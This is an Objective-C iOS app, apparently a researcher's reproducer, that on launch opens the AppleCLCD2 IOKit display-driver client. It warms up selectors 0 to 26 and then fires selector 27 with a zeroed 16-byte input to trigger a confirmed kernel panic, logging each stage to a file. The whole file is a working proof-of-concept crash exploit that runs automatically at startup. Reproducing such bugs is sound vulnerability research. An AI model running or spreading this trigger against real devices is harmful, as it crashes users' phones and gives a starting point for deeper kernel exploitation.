// One-shot replay of the confirmed AppleCLCD2 selector-27 panic on MiPhone.
#import <UIKit/UIKit.h>
#import <IOKit/IOKitLib.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

static void mark(const char *message) {
    puts(message);
    fflush(stdout);
    NSString *documents = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *path = [documents stringByAppendingPathComponent:@"clcd2-trigger.log"];
    FILE *f = fopen(path.fileSystemRepresentation, "a");
    if (!f) return;
    fprintf(f, "%s\n", message);
    fflush(f);
    fsync(fileno(f));
    fclose(f);
}

static void triggerOnce(void) {
    puts("stage=service_lookup"); fflush(stdout);
    io_service_t service = IOServiceGetMatchingService(kIOMainPortDefault,
                                                        IOServiceMatching("AppleCLCD2"));
    if (!service) {
        mark("abort: AppleCLCD2 service unavailable");
        return;
    }

    io_connect_t conn = IO_OBJECT_NULL;
    puts("stage=open_type0"); fflush(stdout);
    kern_return_t kr = IOServiceOpen(service, mach_task_self(), 0, &conn);
    IOObjectRelease(service);
    if (kr != KERN_SUCCESS) {
        char msg[96]; snprintf(msg, sizeof(msg), "abort: IOServiceOpen=0x%08x", kr);
        mark(msg);
        return;
    }

    uint8_t warmInput[16] = {0};
    uint64_t warmOutScalar = 0;
    uint32_t warmOutCount = 1;
    puts("stage=warmup_0_26"); fflush(stdout);
    for (uint32_t sel = 0; sel < 27; sel++) {
        (void)IOConnectCallMethod(conn, sel, NULL, 0,
                                  warmInput, sizeof(warmInput),
                                  &warmOutScalar, &warmOutCount, NULL, NULL);
    }

    uint8_t input[16] = {0};
    uint64_t outScalar = 0;
    uint32_t outScalarCount = 1;
    puts("stage=immediately_before_sel27"); fflush(stdout);
    mark("firing selector=27 structInputSize=16 scalarOutputCount=1 input=zero16");
    kr = IOConnectCallMethod(conn, 27, NULL, 0,
                             input, sizeof(input),
                             &outScalar, &outScalarCount, NULL, NULL);

    char msg[128];
    snprintf(msg, sizeof(msg), "returned: selector=27 kr=0x%08x", kr);
    mark(msg);
    IOServiceClose(conn);
}

@interface AppDelegate : UIResponder <UIApplicationDelegate>
@end

@implementation AppDelegate
- (BOOL)application:(UIApplication *)application didFinishLaunchingWithOptions:(NSDictionary *)options {
    (void)application;
    (void)options;
    mark("launched: clcd2 sel27 one-shot replay");
    triggerOnce();
    return YES;
}
@end

int main(int argc, char *argv[]) {
    @autoreleasepool {
        return UIApplicationMain(argc, argv, nil, NSStringFromClass([AppDelegate class]));
    }
}
